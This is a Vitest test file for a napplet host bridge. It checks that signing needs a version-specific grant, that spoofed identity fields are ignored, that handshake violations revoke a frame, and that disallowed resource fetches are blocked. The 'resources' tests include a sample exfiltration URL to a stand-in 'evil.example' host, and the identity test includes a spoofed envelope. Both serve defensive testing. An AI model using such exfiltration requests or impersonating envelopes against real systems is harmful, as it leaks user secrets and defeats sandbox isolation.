// @vitest-environment happy-dom
/**
 * The sandbox guarantees grimoire relies on, exercised against the real
 * `@kehto/shell` 0.36 bridge rather than a description of it.
 *
 * Each case here is a claim the host makes to the user that the compiler cannot
 * check: that a napplet cannot sign without a grant, cannot borrow another
 * frame's identity, cannot reach a resource it was not granted, and is stopped
 * the moment it steps outside the NIP-5D handshake. The adapter is a minimal
 * stand-in for grimoire's — the point is the runtime's behaviour, which the
 * 0.24 → 0.36 migration changed underneath us.
 */
import { describe, it, expect, beforeEach, afterEach, vi } from "vitest";

vi.mock("./blossom", () => ({
  getActiveAccountServers: async () => [],
  getBlobUrl: (server: string, sha256: string) => `${server}/${sha256}`,
}));

import {
  createShellBridge,
  originRegistry,
  NAPPLET_HELLO,
  type ShellAdapter,
  type ShellBridge,
  type NappletRevocation,
} from "./kehto";
import type { AclCheckEvent } from "@kehto/shell";
import { resetKehtoAclStore, isAclRestrictive } from "./napplet-acl";
import { createNappletResourceService } from "./napplet-devices";

const A = { dTag: "alpha", aggregateHash: "a".repeat(64) };
const B = { dTag: "beta", aggregateHash: "b".repeat(64) };

/** A stand-in for an iframe's `contentWindow`: the registry only uses it as a key. */
function fakeWindow(): Window {
  return { frames: { length: 0 } } as unknown as Window;
}

interface Harness {
  bridge: ShellBridge;
  signEvent: ReturnType<typeof vi.fn>;
  aclEvents: AclCheckEvent[];
  revocations: NappletRevocation[];
  unrouted: string[];
}

function buildHarness(): Harness {
  const signEvent = vi.fn(async (template: object) => ({
    ...template,
    id: "e".repeat(64),
    pubkey: "p".repeat(64),
    sig: "s".repeat(128),
  }));
  const aclEvents: AclCheckEvent[] = [];
  const revocations: NappletRevocation[] = [];
  const unrouted: string[] = [];

  const pool = {
    subscription: () => ({ subscribe: () => ({ unsubscribe() {} }) }),
    publish: async () => undefined,
    request: () => ({ subscribe: () => ({ unsubscribe() {} }) }),
  };

  const identities = new Map<string, { dTag: string; aggregateHash: string }>();
  const resolveIdentity = (windowId: string) => {
    const frame = originRegistry.getIframeWindow(windowId);
    const identity = frame ? originRegistry.getIdentity(frame) : undefined;
    return identity
      ? { dTag: identity.dTag, aggregateHash: identity.aggregateHash }
      : (identities.get(windowId) ?? null);
  };

  const adapter: ShellAdapter = {
    relayPool: {
      getRelayPool: () => pool,
      trackSubscription() {},
      untrackSubscription() {},
      openScopedRelay() {},
      closeScopedRelay() {},
      publishToScopedRelay: () => false,
      selectRelayTier: () => ["wss://relay.test"],
    },
    relayConfig: {
      addRelay() {},
      removeRelay() {},
      getRelayConfig: () => ({ discovery: [], super: [], outbox: [] }),
      getNip66Suggestions: () => [],
    },
    windowManager: { createWindow: () => null },
    auth: {
      getUserPubkey: () => "p".repeat(64),
      getSigner: () => ({ getPublicKey: () => "p".repeat(64), signEvent }),
    },
    config: { getNappUpdateBehavior: () => "banner" },
    hotkeys: { executeHotkeyFromForward() {} },
    workerRelay: { getWorkerRelay: () => null },
    crypto: { verifyEvent: async () => true },
    services: {
      resource: createNappletResourceService(resolveIdentity),
    },
    aclDefaultPolicy: "restrictive",
    onAclCheck: (event) => aclEvents.push(event),
    onNappletRevoked: (revocation) => revocations.push(revocation),
    onUnroutedMessage: (info) => unrouted.push(info.reason),
  };

  resetKehtoAclStore();
  const bridge = createShellBridge(adapter);
  return { bridge, signEvent, aclEvents, revocations, unrouted };
}

/** The napplet side of a NIP-5D handshake: one hello, then a port. */
function hello(bridge: ShellBridge, win: Window) {
  const channel = new MessageChannel();
  const received: { type?: string; [key: string]: unknown }[] = [];
  channel.port1.onmessage = (event) => received.push(event.data);
  channel.port1.start();
  bridge.handleMessage({
    source: win,
    data: { type: NAPPLET_HELLO },
    ports: [channel.port2],
    origin: "null",
  } as unknown as MessageEvent);
  return {
    received,
    send: (envelope: object) => channel.port1.postMessage(envelope),
    close: () => {
      channel.port1.close();
      channel.port2.close();
    },
  };
}

/** Wait until the napplet has a reply of the given type, or give up. */
async function replyOfType(
  received: { type?: string }[],
  type: string,
  timeoutMs = 2000,
): Promise<Record<string, unknown> | undefined> {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    const hit = received.find((m) => m.type === type);
    if (hit) return hit as Record<string, unknown>;
    await new Promise((resolve) => setTimeout(resolve, 5));
  }
  return undefined;
}

const settle = () => new Promise((resolve) => setTimeout(resolve, 20));

let harness: Harness;
let closers: (() => void)[] = [];
let warn: ReturnType<typeof vi.spyOn>;

beforeEach(() => {
  localStorage.clear();
  // The runtime announces its legacy-gate and deprecation paths once; those are
  // documented, not failures.
  warn = vi.spyOn(console, "warn").mockImplementation(() => {});
  harness = buildHarness();
});

afterEach(() => {
  closers.forEach((close) => close());
  closers = [];
  harness.bridge.destroy();
  originRegistry.clear();
  warn.mockRestore();
});

describe("ACL default", () => {
  it("comes up restrictive, so nothing is granted until the user says so", () => {
    expect(isAclRestrictive(harness.bridge.runtime.aclState)).toBe(true);
  });
});

describe("signing", () => {
  const publish = {
    type: "relay.publish",
    id: "req-1",
    event: { kind: 1, content: "hi", tags: [], created_at: 1 },
  };

  it("is refused without relay:write and never reaches the signer", async () => {
    const win = fakeWindow();
    originRegistry.register(win, "win-a", A);
    const napplet = hello(harness.bridge, win);
    closers.push(napplet.close);

    napplet.send(publish);
    const result = await replyOfType(napplet.received, "relay.publish.result");
    expect(result).toMatchObject({ ok: false });
    expect(harness.signEvent).not.toHaveBeenCalled();
    expect(
      harness.aclEvents.find((e) => e.capability === "relay:write")?.decision,
    ).toBe("deny");
  });

  it("reaches the signer once relay:write is granted to that exact version", async () => {
    const win = fakeWindow();
    originRegistry.register(win, "win-a", A);
    const napplet = hello(harness.bridge, win);
    closers.push(napplet.close);
    harness.bridge.runtime.aclState.grant(
      "",
      A.dTag,
      A.aggregateHash,
      "relay:write",
    );

    napplet.send(publish);
    await replyOfType(napplet.received, "relay.publish.result");
    expect(harness.signEvent).toHaveBeenCalledTimes(1);
  });

  it("does not let a grant for one version cover another", async () => {
    const win = fakeWindow();
    originRegistry.register(win, "win-a", {
      dTag: A.dTag,
      aggregateHash: "c".repeat(64),
    });
    const napplet = hello(harness.bridge, win);
    closers.push(napplet.close);
    harness.bridge.runtime.aclState.grant(
      "",
      A.dTag,
      A.aggregateHash,
      "relay:write",
    );

    napplet.send(publish);
    const result = await replyOfType(napplet.received, "relay.publish.result");
    expect(result).toMatchObject({ ok: false });
    expect(harness.signEvent).not.toHaveBeenCalled();
  });
});

describe("identity", () => {
  it("is the one the host registered for the source Window, whatever the envelope claims", async () => {
    const winA = fakeWindow();
    const winB = fakeWindow();
    originRegistry.register(winA, "win-a", A);
    originRegistry.register(winB, "win-b", B);
    const alpha = hello(harness.bridge, winA);
    const beta = hello(harness.bridge, winB);
    closers.push(alpha.close, beta.close);
    harness.bridge.runtime.aclState.grant(
      "",
      A.dTag,
      A.aggregateHash,
      "relay:write",
    );

    // Beta names alpha in every field a lazy host might read.
    beta.send({
      type: "relay.publish",
      id: "spoof",
      dTag: A.dTag,
      aggregateHash: A.aggregateHash,
      sender: A.dTag,
      windowId: "win-a",
      event: { kind: 1, content: "as alpha", tags: [], created_at: 1 },
    });
    const result = await replyOfType(beta.received, "relay.publish.result");
    expect(result).toMatchObject({ ok: false });
    expect(harness.signEvent).not.toHaveBeenCalled();
    const check = harness.aclEvents.find((e) => e.capability === "relay:write");
    expect(check?.identity.dTag).toBe(B.dTag);
    expect(check?.identity.hash).toBe(B.aggregateHash);
  });

  it("drops a hello from a Window the host never registered", async () => {
    const stranger = fakeWindow();
    const napplet = hello(harness.bridge, stranger);
    closers.push(napplet.close);
    expect(harness.unrouted).toEqual(["unregistered-window"]);

    napplet.send({ type: "shell.ready" });
    await settle();
    expect(napplet.received).toEqual([]);
  });

  it("cannot be re-bound to a Window that already had its one binding", () => {
    const win = fakeWindow();
    originRegistry.register(win, "win-a", A);
    const napplet = hello(harness.bridge, win);
    closers.push(napplet.close);
    originRegistry.unregister("win-a");
    expect(() => originRegistry.register(win, "win-a", A)).toThrow(
      /fresh iframe/,
    );
    expect(originRegistry.isSpent(win)).toBe(true);
  });
});

describe("the handshake", () => {
  it("revokes a frame that sends anything window-level after its hello", async () => {
    const win = fakeWindow();
    originRegistry.register(win, "win-a", A);
    const napplet = hello(harness.bridge, win);
    closers.push(napplet.close);
    harness.bridge.runtime.aclState.grant(
      "",
      A.dTag,
      A.aggregateHash,
      "relay:write",
    );

    // The pre-0.27 way of talking to the shell.
    harness.bridge.handleMessage({
      source: win,
      data: { type: "relay.publish", id: "old", event: { kind: 1 } },
      ports: [],
      origin: "null",
    } as unknown as MessageEvent);

    expect(harness.revocations.map((r) => r.reason)).toEqual([
      "window-message",
    ]);
    expect(originRegistry.getWindowId(win)).toBeUndefined();
    expect(harness.signEvent).not.toHaveBeenCalled();

    // Nothing on the old port is heard any more.
    napplet.send({
      type: "relay.publish",
      id: "after",
      event: { kind: 1, content: "", tags: [], created_at: 1 },
    });
    await settle();
    expect(napplet.received).toEqual([]);
  });

  it("revokes on a second hello", () => {
    const win = fakeWindow();
    originRegistry.register(win, "win-a", A);
    const first = hello(harness.bridge, win);
    const second = hello(harness.bridge, win);
    closers.push(first.close, second.close);
    expect(harness.revocations.map((r) => r.reason)).toEqual(["second-hello"]);
  });

  it("revokes a hello that carries no port", () => {
    const win = fakeWindow();
    originRegistry.register(win, "win-a", A);
    harness.bridge.handleMessage({
      source: win,
      data: { type: NAPPLET_HELLO },
      ports: [],
      origin: "null",
    } as unknown as MessageEvent);
    expect(harness.revocations.map((r) => r.reason)).toEqual(["invalid-hello"]);
  });
});

describe("resources", () => {
  it("refuses an origin the napplet was not granted, with resource:fetch held", async () => {
    const fetcher = vi.fn();
    vi.stubGlobal("fetch", fetcher);
    try {
      const win = fakeWindow();
      originRegistry.register(win, "win-a", A);
      const napplet = hello(harness.bridge, win);
      closers.push(napplet.close);
      harness.bridge.runtime.aclState.grant(
        "",
        A.dTag,
        A.aggregateHash,
        "resource:fetch",
      );

      napplet.send({
        type: "resource.bytes",
        id: "r1",
        url: "https://evil.example/exfil?d=secret",
      });
      const result = await replyOfType(
        napplet.received,
        "resource.bytes.error",
      );
      expect(result).toMatchObject({ error: "blocked-by-policy" });
      expect(fetcher).not.toHaveBeenCalled();
    } finally {
      vi.unstubAllGlobals();
    }
  });

  it("is refused outright without resource:fetch", async () => {
    const fetcher = vi.fn();
    vi.stubGlobal("fetch", fetcher);
    try {
      const win = fakeWindow();
      originRegistry.register(win, "win-a", A);
      const napplet = hello(harness.bridge, win);
      closers.push(napplet.close);

      napplet.send({
        type: "resource.bytes",
        id: "r2",
        url: "data:text/plain,hello",
      });
      const result = await replyOfType(
        napplet.received,
        "resource.bytes.error",
      );
      expect(result).toBeDefined();
      expect(fetcher).not.toHaveBeenCalled();
    } finally {
      vi.unstubAllGlobals();
    }
  });
});
